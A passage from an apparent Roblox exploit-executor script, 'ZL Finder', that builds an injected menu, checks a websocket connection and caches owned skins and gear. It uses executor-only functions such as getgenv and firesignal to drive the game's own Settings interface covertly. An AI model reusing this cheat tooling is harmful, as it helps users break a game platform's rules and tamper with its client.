			TextButton2.Font = Enum.Font.GothamBlack
			TextButton2.TextSize = 13
			TextButton2.Parent = Frame

			local UICorner2 = Instance.new("UICorner")

			UICorner2.CornerRadius = UDim.new(0, 8)
			UICorner2.Parent = TextButton2
			TextButton2.MouseButton1Click:Connect(function()
				t1.stopAutoSend()
				ScreenGui:Destroy()
			end)
		end
	end
end

pcall(function()
	if getgenv then
		getgenv().__ZL_FINDER_UNLOAD = t1.unloadZLFinder
		getgenv().__ZL_FINDER_RELOAD = t1.reloadZLFinder
		getgenv().__ZL_FINDER_RUNNING = true
	end
end)

do
	local ScreenGui = Instance.new("ScreenGui")

	ScreenGui.Name = "ZLFinderReloadBtn"
	ScreenGui.ResetOnSpawn = false
	ScreenGui.IgnoreGuiInset = true
	pcall(function()
		ScreenGui.Parent = game:GetService("CoreGui")
	end)

	if not ScreenGui.Parent then
		pcall(function()
			ScreenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
		end)
	end

	t1.reloadGui = ScreenGui
	ScreenGui.Enabled = false

	local Frame = Instance.new("Frame")

	Frame.Name = "MiniRoot"
	Frame.Size = UDim2.new(0, 150, 0, 36)
	Frame.Position = UDim2.new(0.5, 265, 0, 10)
	Frame.BackgroundTransparency = 1
	Frame.ZIndex = 3000
	Frame.Parent = ScreenGui

	local TextButton = Instance.new("TextButton")

	TextButton.Name = "MiniMenuButton"
	TextButton.Size = UDim2.new(0, 110, 0, 36)
	TextButton.Position = UDim2.new(0, 0, 0, 0)
	TextButton.Text = "ZL Menu"
	TextButton.TextSize = 13
	TextButton.Font = Enum.Font.GothamBold
	TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
	TextButton.BackgroundColor3 = Color3.fromRGB(40, 120, 220)
	TextButton.BackgroundTransparency = 0.12
	TextButton.BorderSizePixel = 0
	TextButton.AutoButtonColor = false
	TextButton.ZIndex = 3001
	TextButton.Parent = Frame

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 10)
	UICorner.Parent = TextButton

	local UIStroke = Instance.new("UIStroke")

	UIStroke.Color = Color3.fromRGB(120, 180, 255)
	UIStroke.Thickness = 1.2
	UIStroke.Transparency = 0.35
	UIStroke.Parent = TextButton

	local Frame2 = Instance.new("Frame")

	Frame2.Name = "MiniPanel"
	Frame2.Size = UDim2.new(0, 200, 0, 150)
	Frame2.Position = UDim2.new(0, 0, 0, 42)
	Frame2.BackgroundColor3 = Color3.fromRGB(22, 22, 26)
	Frame2.BackgroundTransparency = 0.08
	Frame2.BorderSizePixel = 0
	Frame2.Visible = false
	Frame2.ZIndex = 3002
	Frame2.Parent = Frame

	local UICorner2 = Instance.new("UICorner")

	UICorner2.CornerRadius = UDim.new(0, 10)
	UICorner2.Parent = Frame2

	local UIStroke2 = Instance.new("UIStroke")

	UIStroke2.Color = Color3.fromRGB(80, 80, 100)
	UIStroke2.Thickness = 1
	UIStroke2.Transparency = 0.3
	UIStroke2.Parent = Frame2

	local UIListLayout = Instance.new("UIListLayout")

	UIListLayout.Padding = UDim.new(0, 6)
	UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
	UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
	UIListLayout.Parent = Frame2

	local UIPadding = Instance.new("UIPadding")

	UIPadding.PaddingTop = UDim.new(0, 8)
	UIPadding.PaddingBottom = UDim.new(0, 8)
	UIPadding.Parent = Frame2

	local function createTextButton(p63, p64, p65, p66)
		local TextButton2 = Instance.new("TextButton")

		TextButton2.Name = p63
		TextButton2.Size = UDim2.new(1, -16, 0, 32)
		TextButton2.BackgroundColor3 = p66 or Color3.fromRGB(40, 40, 48)
		TextButton2.BackgroundTransparency = 0.1
		TextButton2.BorderSizePixel = 0
		TextButton2.Text = p64
		TextButton2.TextColor3 = Color3.fromRGB(240, 240, 245)
		TextButton2.TextSize = 12
		TextButton2.Font = Enum.Font.GothamBold
		TextButton2.AutoButtonColor = false
		TextButton2.ZIndex = 3003
		TextButton2.LayoutOrder = p65
		TextButton2.Parent = Frame2

		local UICorner3 = Instance.new("UICorner")

		UICorner3.CornerRadius = UDim.new(0, 8)
		UICorner3.Parent = TextButton2

		return TextButton2
	end

	local OptReload = createTextButton("OptReload", "Reload once", 1, Color3.fromRGB(40, 120, 220))
	local OptSpam = createTextButton("OptSpam", "Spam reload till fixed: OFF", 2, Color3.fromRGB(75, 75, 90))

	local function refreshMiniMenu()
		if t1.spamReloadUntilFixed then
			OptSpam.Text = "Spam reload till fixed: ON"
			OptSpam.BackgroundColor3 = Color3.fromRGB(20, 90, 135)
		else
			OptSpam.Text = "Spam reload till fixed: OFF"
			OptSpam.BackgroundColor3 = Color3.fromRGB(75, 75, 90)
		end

		if t1.isWsHealthy then
			if t1.isWsHealthy() then
				TextButton.BackgroundColor3 = Color3.fromRGB(40, 150, 90)
				UIStroke.Color = Color3.fromRGB(120, 255, 180)
			else
				TextButton.BackgroundColor3 = Color3.fromRGB(40, 120, 220)
				UIStroke.Color = Color3.fromRGB(120, 180, 255)
			end
		else
			TextButton.BackgroundColor3 = Color3.fromRGB(40, 120, 220)
			UIStroke.Color = Color3.fromRGB(120, 180, 255)

			return
		end
	end

	t1._refreshMiniMenu = refreshMiniMenu
	refreshMiniMenu()
	OptReload.MouseButton1Click:Connect(function()
		task.spawn(function()
			if type(t1.reloadZLFinder) == "function" then
				t1.reloadZLFinder()
			end

			refreshMiniMenu()
		end)
	end)
	OptSpam.MouseButton1Click:Connect(function()
		if t1.spamReloadUntilFixed then
			t1.stopSpamReloadUntilFixed()
		else
			t1.startSpamReloadUntilFixed()
		end

		refreshMiniMenu()
	end)

	local visible = false

	local function v281()
		visible = not visible
		Frame2.Visible = visible
		TextButton.Text = visible and "ZL Menu ▲" or "ZL Menu"
	end

	local u282 = false
	local u283 = false
	local Position
	local Position2

	TextButton.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 then
			u282 = true
			u283 = false
			Position = input.Position
			Position2 = Frame.Position

			return
		elseif input.UserInputType == Enum.UserInputType.Touch then
			u282 = true
			u283 = false
			Position = input.Position
			Position2 = Frame.Position
		end
	end)
	UserInputService.InputChanged:Connect(function(input)
		if not u282 then
			return
		end

		if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
			local v286 = input.Position - Position

			if v286.Magnitude > 8 then
				u283 = true
			end

			if u283 then
				Frame.Position = UDim2.new(Position2.X.Scale, Position2.X.Offset + v286.X, Position2.Y.Scale, Position2.Y.Offset + v286.Y)
			end
		end
	end)
	UserInputService.InputEnded:Connect(function(input)
		if not u282 then
			return
		end

		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			u282 = false

			if not u283 then
				v281()
			end

			task.delay(0.05, function()
				u283 = false
			end)
		end
	end)
	task.spawn(function()
		while ScreenGui and ScreenGui.Parent do
			pcall(refreshMiniMenu)
			task.wait(2)
		end
	end)
end

t1.aquaticSettings = {
	Aquatic = "rbxassetid://100987404805977",
	["Bunny Basket"] = "rbxassetid://103854752453800",
	Candy = "rbxassetid://95295980395057",
	Christmas = "rbxassetid://82581266228221",
	Cursed = "rbxassetid://103442397385310",
	Cyber = "rbxassetid://70704569365791",
	Diamond = "rbxassetid://129081602059395",
	Divine = "rbxassetid://123619895457714",
	Easter = "rbxassetid://101004973484528",
	Galaxy = "rbxassetid://106862562813227",
	Gingerbread = "rbxassetid://85315107374050",
	Gold = "rbxassetid://80252148814852",
	Halloween = "rbxassetid://78069578479722",
	Headless = "rbxassetid://127794717088326",
	["John Pork"] = "rbxassetid://103526057900666",
	Lava = "rbxassetid://97577086368828",
	Lucky = "rbxassetid://99633507283702",
	Meowl = "rbxassetid://106055459107464",
	["Pot of Gold"] = "rbxassetid://104285709377050",
	Radioactive = "rbxassetid://102411245785930",
	Rainbow = "rbxassetid://131742943178952",
	Octo = "rbxassetid://117203223532989",
	Rose = "rbxassetid://87697470314885",
	Skibidi = "rbxassetid://115813831981880",
	Spyder = "rbxassetid://119443420474301",
	Strawberry = "rbxassetid://121254385285365",
	Summer = "rbxassetid://121389162032475",
	Taco = "rbxassetid://109613830616820",
	Valentines = "rbxassetid://72064872429166",
	YinYang = "rbxassetid://123280721293513"
}
t1.skinsSettings = {
	skins = nil,
	timestamp = 0
}
t1.saveOwnedSkinCache = function(p67)
	if not writefile then
		return
	end

	pcall(function()
		writefile("ZLChat_Skins.txt", HttpService:JSONEncode(p67))
	end)
end

do
	t1.loadOwnedSkinCache = function()
		if not readfile or not isfile then
			return nil
		end

		local ok, result = pcall(function()
			if isfile("ZLChat_Skins.txt") then
				return HttpService:JSONDecode(readfile("ZLChat_Skins.txt"))
			end

			return nil
		end)

		if ok then
			if type(result) == "table" then
				return result
			end
		end

		return nil
	end
end

t1.prepareSettingsForSkinScan = function()
	local PlayerGui = LocalPlayer:FindFirstChild("PlayerGui")

	if not PlayerGui then
		return false
	end

	local Settings = PlayerGui:FindFirstChild("Settings")

	if not Settings then
		return false
	end

	local Settings2 = Settings:FindFirstChild("Settings")

	if not Settings2 then
		return false
	end

	local Header = Settings2:FindFirstChild("Header")

	if not Header then
		return false
	end

	local Close = Header:FindFirstChild("Close")

	if not Close then
		return false
	end

	pcall(function()
		firesignal(Close.MouseButton1Click)
	end)
	pcall(function()
		firesignal(Close.Activated)
	end)

	return true
end
t1.scanOwnedSkinButtons = function(p68)
	local t11 = {}
	local t12 = {}

	for _, descendant in ipairs(p68:GetDescendants()) do
		if descendant:IsA("ImageButton") and t1.aquaticSettings[descendant.Name] and not t12[descendant.Name] then
			t12[descendant.Name] = true

			local Locked = descendant:FindFirstChild("Locked", true)

			if Locked == nil or Locked.Visible ~= true then
				table.insert(t11, {
					name = descendant.Name,
					image = t1.aquaticSettings[descendant.Name]
				})
			end
		end
	end

	return t11
end
getPlayerOwnedSkinsFromGUI = function(p69)
	if not p69 and t1.skinsSettings.skins and tick() - t1.skinsSettings.timestamp < 300 then
		return t1.skinsSettings.skins
	end

	if not (p69 or t1.skinsSettings.skins) then
		local v299 = t1.loadOwnedSkinCache()

		if v299 then
			print("[Skins] Cargando desde archivo: " .. #v299 .. " skins")
			t1.skinsSettings.skins = v299
			t1.skinsSettings.timestamp = tick()

			return v299
		end
	end

	local PlayerGui = LocalPlayer:FindFirstChild("PlayerGui")

	if not PlayerGui then
		return {}
	end

	local Settings = PlayerGui:FindFirstChild("Settings")

	if not Settings then
		warn("[Skins] Settings no encontrado")

		return {}
	end

	local Settings2 = Settings:FindFirstChild("Settings")

	if not Settings2 then
		warn("[Skins] Settings.Settings no encontrado")

		return {}
	end

	local v303 = false
	local v304, v305, v306 = ipairs(Settings2:GetDescendants())
	local v307 = v10(v304, v305, v306)

	while true do
		local v308 = table.pack(v307())

		if v308[1] then
			local v309 = v308[3]

			if v309:IsA("ImageButton") and t1.aquaticSettings[v309.Name] then
				v303 = true

				break
			end
		else
			break
		end
	end

	local v310

	if v303 then
		v310 = t1.scanOwnedSkinButtons(Settings2)
	else
		local Visible = Settings2.Visible
		local Position = Settings2.Position
		local BackgroundTransparency = Settings2.BackgroundTransparency

		pcall(function()
			Settings2.Position = UDim2.new(0, 0, 0, -10000)
			Settings2.BackgroundTransparency = 1
		end)

		local t13 = {}

		for _, descendant in ipairs(Settings2:GetDescendants()) do
			if descendant:IsA("GuiObject") and descendant.Visible then
				pcall(function()
					t13[descendant] = true
					descendant.Visible = false
				end)
			end
		end

		if not Visible then
			t1.prepareSettingsForSkinScan()

			local n4 = 0

			while n4 < 0.01 do
				local n5 = 0

				for _, descendant in ipairs(Settings2:GetDescendants()) do
					if descendant:IsA("ImageButton") and t1.aquaticSettings[descendant.Name] then
						n5 += 1
					end
				end

				if n5 >= 5 then
					break
				end

				task.wait(0.02)
				n4 += 0.01
			end
		end

		v310 = t1.scanOwnedSkinButtons(Settings2)

		if not Visible then
			t1.prepareSettingsForSkinScan()
		end

		pcall(function()
			Settings2.Position = Position
			Settings2.BackgroundTransparency = BackgroundTransparency
		end)

		for k in pairs(t13) do
			if k and k.Parent then
				pcall(function()
					k.Visible = true
				end)
			end
		end
	end

	t1.skinsSettings.skins = v310
	t1.skinsSettings.timestamp = tick()
	t1.saveOwnedSkinCache(v310)

	return v310
end
task.spawn(function()
	task.wait(0.1)
	pcall(function()
		getPlayerOwnedSkinsFromGUI()
	end)
end)
t1.collectOwnedGear = function()
	local t14 = {}
	local t15 = {}
	local t16 = {
		["Santa's Sleigh"] = "rbxassetid://106575011463424",
		["Cupid's Wings"] = "rbxassetid://125592127726740",
		["Witch's Broom"] = "rbxassetid://118466141203194",
		Waverider = "rbxassetid://125399512921257",
		["Radioactive Airstrike"] = "rbxassetid://73753077277254",
		["Yin Yang Lamp"] = "rbxassetid://106398585307279",
		["Demon's Head"] = "rbxassetid://98312790037177",
		["Lava Blaster"] = "rbxassetid://204508521",
		["Blackhole Bomb"] = "rbxassetid://27295735"
	}
	local Backpack = LocalPlayer:FindFirstChild("Backpack")

	if Backpack then
		for _, child in ipairs(Backpack:GetChildren()) do
			local Name = child.Name

			if child:IsA("Tool") and t16[Name] then
				if not t15[Name] then
					t15[Name] = true
					table.insert(t14, {
						name = Name,
						image = t16[Name],
						type = "gear"
					})
				end
			end
		end
	else
		print("⚠️ Backpack no encontrado")
	end

	local Character = LocalPlayer.Character

	if Character then
		for _, child in ipairs(Character:GetChildren()) do
			local Name = child.Name

			if child:IsA("Tool") and t16[Name] and not t15[Name] then
				t15[Name] = true
				table.insert(t14, {
					name = Name,
					image = t16[Name],
					type = "gear"
				})
				print("✅ Gear encontrado (Character):", Name)
			end
		end
	end

	print("📊 Owned gears:", #t14)

	return t14
end
t1.getListingCooldownDuration = function()
	return 5
end
t1.canPublishListing = function()
	local v333 = math.max(0, math.ceil((t1.nextListingAt or 0) - os.clock()))

	return v333 == 0, math.floor(v333 / 60), v333 % 60
end
t1.tryBeginListing = function()
	local v334, v335, v336 = t1.canPublishListing()

	if v334 then
		t1.nextListingAt = os.clock() + 5

		return true
	end

	showNotification("Posting cooldown", string.format("Wait %d:%02d before posting again.", v335, v336), 3)

	return false
end
t1.ballSettings = {
	Ball = {
		Display = "Ball",
		Icon = "rbxassetid://140558017167121",
		Color = Color3.fromRGB(255, 255, 255)
	},
	Burger = {
		Display = "Burger",
		Icon = "rbxassetid://137182370107419",
		Color = Color3.fromRGB(0, 190, 235)
	},
	["Job Application"] = {
		Display = "Job Application",
		Icon = "rbxassetid://88671921613505",
		Color = Color3.fromRGB(255, 255, 255)
	},
	["Raining Money"] = {
		Display = "Raining Money",
		Icon = "rbxassetid://84915251413289",
		Color = Color3.fromRGB(71, 255, 86)
	},
	Sun = {
		Display = "Sun",
		Icon = "rbxassetid://129835149959879",
		Color = Color3.fromRGB(0, 210, 255)
	},
	Bull = {
		Display = "Bull",
		Icon = "rbxassetid://97258838600234",
		Color = Color3.fromRGB(171, 87, 57)
	},
	["Spooky Skeleton"] = {
		Display = "Spooky Skeleton",
		Icon = "rbxassetid://91343515842591",
		Color = Color3.fromRGB(255, 255, 255)
	},
	["Vampire Skeleton"] = {
		Display = "Vampire Skeleton",
		Icon = "rbxassetid://91371356306138",
		Color = Color3.fromRGB(200, 16, 46)
	},
	["Witch Skeleton"] = {
		Display = "Witch Skeleton",
		Icon = "rbxassetid://133356472546447",
		Color = Color3.fromRGB(155, 77, 255)
	},
	Bee = {
		Display = "Bee",
		Icon = "rbxassetid://89703136913431",
		Color = Color3.fromRGB(0, 225, 255)
	},
	["Fire Bee"] = {
		Display = "Fire Bee",
		Icon = "rbxassetid://84904404144367",
		Color = Color3.fromRGB(255, 105, 27)
	},
	["Ice Bee"] = {
		Display = "Ice Bee",
		Icon = "rbxassetid://101102666494424",
		Color = Color3.fromRGB(135, 229, 255)
	},
	["Queen Bee"] = {
		Display = "Queen Bee",
		Icon = "rbxassetid://106126274341664",
		Color = Color3.fromRGB(0, 225, 255)
	},
	Taco = {
		Display = "Taco",
		Icon = "rbxassetid://89041930759464",
		Color = Color3.fromRGB(100, 220, 245)
	},
	Nyan = {
		Display = "Nyan",
		Icon = "rbxassetid://104229924295526",
		Color = Color3.fromRGB(238, 89, 255)
	},
	Galactic = {
		Display = "Galactic",
		Icon = "rbxassetid://99181785766598",
		Color = Color3.fromRGB(125, 89, 255)
	},
	Fireworks = {
		Display = "Fireworks",
		Icon = "rbxassetid://121100427764858",
		Color = Color3.fromRGB(255, 40, 40)
	},
	Zombie = {
		Display = "Zombie",
		Icon = "rbxassetid://110723387483939",
		Color = Color3.fromRGB(74, 255, 71)
	},
	Claws = {
		Display = "Claws",
		Icon = "rbxassetid://104964195846833",
		Color = Color3.fromRGB(235, 57, 26)
	},
	Glitched = {
		Display = "Glitched",
		Icon = "rbxassetid://121332433272976",
		Color = Color3.fromRGB(167, 94, 223)
	},
	Bubblegum = {
		Display = "Bubblegum",
		Icon = "rbxassetid://100601425541874",
		Color = Color3.fromRGB(240, 88, 254)
	},
	Fire = {
		Display = "Fire",
		Icon = "rbxassetid://118283346037788",
		Color = Color3.fromRGB(0, 165, 220)
	},
	Wet = {
		Display = "Wet",
		Icon = "rbxassetid://78474194088770",
		Color = Color3.fromRGB(30, 130, 220)
	},
	Snowy = {
		Display = "Snowy",
		Icon = "rbxassetid://83627475909869",
		Color = Color3.fromRGB(255, 255, 255)
	},
	Cometstruck = {
		Display = "Comet-struck",
		Icon = "rbxassetid://127455440418221",
		Color = Color3.fromRGB(175, 30, 220)
	},
	Explosive = {
		Display = "Explosive",
		Icon = "rbxassetid://97725744252608",
		Color = Color3.fromRGB(0, 165, 220)
	},
	Disco = {
		Display = "Disco",
		Icon = "rbxassetid://82620342632406",
		Color = Color3.fromRGB(232, 99, 255)
	},
	["10B"] = {
		Display = "10B",
		Icon = "rbxassetid://134655415681926",
		Color = Color3.fromRGB(255, 40, 40)
	},
	["Shark Fin"] = {
		Display = "Shark Fin",
		Icon = "rbxassetid://104985313532149",
		Color = Color3.fromRGB(30, 130, 220)
	},
	["Matteo Hat"] = {
		Display = "Matteo Hat",
		Icon = "rbxassetid://115664804212096",
		Color = Color3.fromRGB(255, 150, 29)
	},
	Brazil = {
		Display = "Brazil",
		Icon = "rbxassetid://75650816341229",
		Color = Color3.fromRGB(0, 255, 0)
	},
	Sleepy = {
		Display = "Sleepy",
		Icon = "rbxassetid://115001117876534",
		Color = Color3.fromRGB(39, 71, 255)
	},
	Lightning = {
		Display = "Lightning",
		Icon = "rbxassetid://139729696247144",
		Color = Color3.fromRGB(0, 229, 255)
	},
	UFO = {
		Display = "UFO",
		Icon = "rbxassetid://110910518481052",
		Color = Color3.fromRGB(0, 255, 0)
	},
	Spider = {
		Display = "Spider",
		Icon = "rbxassetid://117478971325696",
		Color = Color3.fromRGB(255, 255, 255)
	},
	Strawberry = {
		Display = "Strawberry",
		Icon = "rbxassetid://84731118566493",
		Color = Color3.fromRGB(232, 38, 56)
	},
	Paint = {
		Display = "Paint",
		Icon = "rbxassetid://119591742504251",
		Color = Color3.fromRGB(0, 210, 255)
	},
	Skeleton = {
		Display = "Skeleton",
		Icon = "rbxassetid://89591838221335",
		Color = Color3.fromRGB(255, 255, 255)
	},
	Sombrero = {
		Display = "Sombrero",
		Icon = "rbxassetid://95128039793845",
		Color = Color3.fromRGB(250, 199, 17)
	},
	Tie = {
		Display = "Tie",
		Icon = "rbxassetid://103610037004911",
		Color = Color3.fromRGB(0, 190, 255)
	},
	["Witch Hat"] = {
		Display = "Witch Hat",
		Icon = "rbxassetid://123964048606874",
		Color = Color3.fromRGB(127, 81, 207)
	},
	Indonesia = {
		Display = "Indonesia",
		Icon = "rbxassetid://93350414974589",
		Color = Color3.fromRGB(251, 61, 41)
	},
	Meowl = {
		Display = "Meowl",
		Icon = "rbxassetid://114748221761549",
		Color = Color3.fromRGB(255, 255, 255)
	},
	["RIP Gravestone"] = {
		Display = "RIP Gravestone",
		Icon = "rbxassetid://123115843719383",
		Color = Color3.fromRGB(255, 255, 255)
	},
	["Jackolantern Pet"] = {
		Display = "Jackolantern Pet",
		Icon = "rbxassetid://97054765273857",
		Color = Color3.fromRGB(0, 165, 220)
	},
	["Santa Hat"] = {
		Display = "Santa Hat",
		Icon = "rbxassetid://88375043733582",
		Color = Color3.fromRGB(206, 77, 76)
	},
	["Reindeer Pet"] = {
		Display = "Reindeer Pet",
		Icon = "rbxassetid://70894779883038",
		Color = Color3.fromRGB(255, 255, 255)
	},
	Skibidi = {
		Display = "Skibidi",
		Icon = "rbxassetid://83384385019272",
		Color = Color3.fromRGB(255, 255, 255)
	},
	["26"] = {
		Display = "26",
		Icon = "rbxassetid://80468035315420",
		Color = Color3.fromRGB(255, 237, 44)
	},
	Rose = {
		Display = "Rose",
		Icon = "rbxassetid://135489065859287",
		Color = Color3.fromRGB(217, 80, 80)
	},
	[" :3"] = {
		Display = ":3",
		Icon = "rbxassetid://108293878529172",
		Color = Color3.fromRGB(255, 255, 255)
	},
	[":3"] = {
		Display = ":3",
		Icon = "rbxassetid://108293878529172",
		Color = Color3.fromRGB(255, 255, 255)
	},
	Chocolate = {
		Display = "Chocolate",
		Icon = "rbxassetid://81641382604997",
		Color = Color3.fromRGB(113, 54, 0)
	},
	Halo = {
		Display = "Halo",
		Icon = "rbxassetid://98316436141359",
		Color = Color3.fromRGB(255, 209, 59)
	},
	Lucky = {
		Display = "Lucky",
		Icon = "rbxassetid://124098467754457",
		Color = Color3.fromRGB(142, 227, 63)
	},
	["Orange Balloon"] = {
		Display = "Orange Balloon",
		Icon = "rbxassetid://83111173051279",
		Color = Color3.fromRGB(252, 120, 28)
	},
	["Green Balloon"] = {
		Display = "Green Balloon",
		Icon = "rbxassetid://75222826429094",
		Color = Color3.fromRGB(56, 233, 83)
	},
	["Blue Balloon"] = {
		Display = "Blue Balloon",
		Icon = "rbxassetid://128841931686463",
		Color = Color3.fromRGB(59, 128, 239)
	},
	["Red Balloon"] = {
		Display = "Red Balloon",
		Icon = "rbxassetid://119661964026012",
		Color = Color3.fromRGB(226, 42, 42)
	},
	["Pink Balloon"] = {
		Display = "Pink Balloon",
		Icon = "rbxassetid://114128099162490",
		Color = Color3.fromRGB(248, 61, 146)
	},
	["Rainbow Balloon"] = {
		Display = "Rainbow Balloon",
		Icon = "rbxassetid://112821854659961",
		Color = Color3.fromRGB(255, 255, 255)
	},
	Granny = {
		Display = "Granny",
		Icon = "rbxassetid://73467619616299",
		Color = Color3.fromRGB(255, 255, 255)
	},
	["Bunny Ears"] = {
		Display = "Bunny Ears",
		Icon = "rbxassetid://118516289496954",
		Color = Color3.fromRGB(244, 92, 129)
	},
	["Orange Egg"] = {
		Display = "Orange Egg",
		Icon = "rbxassetid://76307362192037",
		Color = Color3.fromRGB(252, 120, 28)
	},
	["Green Egg"] = {
		Display = "Green Egg",
		Icon = "rbxassetid://94602857440295",
		Color = Color3.fromRGB(56, 233, 83)
	},
	["Blue Egg"] = {
		Display = "Blue Egg",
		Icon = "rbxassetid://109212886335786",
		Color = Color3.fromRGB(59, 128, 239)
	},
	["Pink Egg"] = {
		Display = "Pink Egg",
		Icon = "rbxassetid://133939661230277",
		Color = Color3.fromRGB(248, 61, 146)
	},
	["John Pork"] = {
		Display = "John Pork",
		Icon = "rbxassetid://117176397136731",
		Color = Color3.fromRGB(234, 138, 131)
	},
	["1 Year"] = {
		Display = "1 Year",
		Icon = "rbxassetid://139663830647832",
		Color = Color3.fromRGB(0, 220, 255)
	},
	["Aura Shades"] = {
		Display = "Aura Shades",
		Icon = "rbxassetid://89908570233459",
		Color = Color3.fromRGB(255, 255, 255)
	},
	Algeria = {
		Display = "Algeria",
		Icon = "rbxassetid://126645378937712",
		Color = Color3.fromRGB(0, 98, 51)
	},
	Argentina = {
		Display = "Argentina",
		Icon = "rbxassetid://79796660874224",
		Color = Color3.fromRGB(116, 172, 223)
	},
	Australia = {
		Display = "Australia",
		Icon = "rbxassetid://94936867305620",
		Color = Color3.fromRGB(1, 33, 105)
	},
	Austria = {
		Display = "Austria",
		Icon = "rbxassetid://102600837969356",
		Color = Color3.fromRGB(237, 41, 57)
	},
	Belgium = {
		Display = "Belgium",
		Icon = "rbxassetid://113264720821551",
		Color = Color3.fromRGB(253, 218, 36)
	},
	["Bosnia and Herzegovina"] = {
		Display = "Bosnia",
		Icon = "rbxassetid://72934644401407",
		Color = Color3.fromRGB(0, 56, 168)
	},
	Canada = {
		Display = "Canada",
		Icon = "rbxassetid://133805277922190",
		Color = Color3.fromRGB(0, 190, 255)
	},
	["Cape Verde"] = {
		Display = "Cape Verde",
		Icon = "rbxassetid://89265279654526",
		Color = Color3.fromRGB(0, 56, 147)
	},
	Colombia = {
		Display = "Colombia",
		Icon = "rbxassetid://77527478867878",
		Color = Color3.fromRGB(252, 209, 22)
	},
	Croatia = {
		Display = "Croatia",
		Icon = "rbxassetid://81727700273645",
		Color = Color3.fromRGB(0, 190, 255)
	},
	Curacao = {
		Display = "Curacao",
		Icon = "rbxassetid://135407688815556",
		Color = Color3.fromRGB(0, 56, 168)
	},
	Czechia = {
		Display = "Czechia",
		Icon = "rbxassetid://116629639484837",
		Color = Color3.fromRGB(17, 69, 126)
	},
	["DR Congo"] = {
		Display = "DR Congo",
		Icon = "rbxassetid://131131447033897",
		Color = Color3.fromRGB(0, 127, 255)
	},
	Ecuador = {
		Display = "Ecuador",
		Icon = "rbxassetid://91374775921195",
		Color = Color3.fromRGB(255, 221, 0)
	},
	Egypt = {
		Display = "Egypt",
		Icon = "rbxassetid://118941157278248",
		Color = Color3.fromRGB(206, 17, 38)
	},
	England = {
		Display = "England",
		Icon = "rbxassetid://70728023584718",
		Color = Color3.fromRGB(200, 16, 46)
	},
	France = {
		Display = "France",
		Icon = "rbxassetid://139926928202319",
		Color = Color3.fromRGB(0, 85, 164)
	},
	Germany = {
		Display = "Germany",
		Icon = "rbxassetid://119225017636613",
		Color = Color3.fromRGB(255, 206, 0)
	},
	Ghana = {
		Display = "Ghana",
		Icon = "rbxassetid://122390908548402",
		Color = Color3.fromRGB(206, 17, 38)
	},
	Haiti = {
		Display = "Haiti",
		Icon = "rbxassetid://84305039147128",
		Color = Color3.fromRGB(0, 32, 159)
	},
	Iran = {
		Display = "Iran",
		Icon = "rbxassetid://89785490933486",
		Color = Color3.fromRGB(35, 159, 64)
	},
	Iraq = {
		Display = "Iraq",
		Icon = "rbxassetid://74578622541535",
		Color = Color3.fromRGB(206, 17, 38)
	},
	["Ivory Coast"] = {
		Display = "Ivory Coast",
		Icon = "rbxassetid://84590645227432",
		Color = Color3.fromRGB(255, 130, 0)
	},
	Japan = {
		Display = "Japan",
		Icon = "rbxassetid://93737073361391",
		Color = Color3.fromRGB(188, 0, 45)
	},
	Jordan = {
		Display = "Jordan",
		Icon = "rbxassetid://97466255701928",
		Color = Color3.fromRGB(206, 17, 38)
	},
	Mexico = {
		Display = "Mexico",
		Icon = "rbxassetid://89360098281385",
		Color = Color3.fromRGB(0, 104, 71)
	},
	Morocco = {
		Display = "Morocco",
		Icon = "rbxassetid://94977806542548",
		Color = Color3.fromRGB(193, 39, 45)
	},
	Netherlands = {
		Display = "Netherlands",
		Icon = "rbxassetid://81971617885521",
		Color = Color3.fromRGB(174, 28, 40)
	},
	["New Zealand"] = {
		Display = "New Zealand",
		Icon = "rbxassetid://136057500217480",
		Color = Color3.fromRGB(0, 34, 105)
	},
	Norway = {
		Display = "Norway",
		Icon = "rbxassetid://97010965749109",
		Color = Color3.fromRGB(186, 12, 47)
	},
	Panama = {
		Display = "Panama",
		Icon = "rbxassetid://90138376478527",
		Color = Color3.fromRGB(0, 32, 91)
	},
	Paraguay = {
		Display = "Paraguay",
		Icon = "rbxassetid://139994983531343",
		Color = Color3.fromRGB(213, 43, 30)
	},
	Portugal = {
		Display = "Portugal",
		Icon = "rbxassetid://71132525336687",
		Color = Color3.fromRGB(0, 102, 0)
	},
	Qatar = {
		Display = "Qatar",
		Icon = "rbxassetid://139731424483232",
		Color = Color3.fromRGB(139, 21, 56)
	},
	["Saudi Arabia"] = {
		Display = "Saudi Arabia",
		Icon = "rbxassetid://97076334125382",
		Color = Color3.fromRGB(0, 108, 53)
	},
	Scotland = {
		Display = "Scotland",
		Icon = "rbxassetid://97401954626323",
		Color = Color3.fromRGB(0, 94, 184)
	},
	Senegal = {
		Display = "Senegal",
		Icon = "rbxassetid://114894433972350",
		Color = Color3.fromRGB(0, 133, 63)
	},
	["South Africa"] = {
		Display = "South Africa",
		Icon = "rbxassetid://88634993180325",
		Color = Color3.fromRGB(0, 119, 73)
	},
	["South Korea"] = {
		Display = "South Korea",
		Icon = "rbxassetid://136456304313107",
		Color = Color3.fromRGB(205, 46, 58)
	},
	Spain = {
		Display = "Spain",
		Icon = "rbxassetid://125927208337856",
		Color = Color3.fromRGB(198, 0, 43)
	},
	Sweden = {
		Display = "Sweden",
		Icon = "rbxassetid://108275156059907",
		Color = Color3.fromRGB(0, 106, 167)
	},
	Switzerland = {
		Display = "Switzerland",
		Icon = "rbxassetid://122360641367339",
		Color = Color3.fromRGB(0, 190, 255)
	},
	Tunisia = {
		Display = "Tunisia",
		Icon = "rbxassetid://125638572659205",
		Color = Color3.fromRGB(231, 0, 19)
	},
	Turkey = {
		Display = "Turkey",
		Icon = "rbxassetid://71740682353857",
		Color = Color3.fromRGB(227, 10, 23)
	},
	["United States"] = {
		Display = "United States",
		Icon = "rbxassetid://92441507391370",
		Color = Color3.fromRGB(10, 49, 97)
	},
	Uruguay = {
		Display = "Uruguay",
		Icon = "rbxassetid://102848070326629",
		Color = Color3.fromRGB(0, 56, 168)
	},
	Uzbekistan = {
		Display = "Uzbekistan",
		Icon = "rbxassetid://116936548725229",
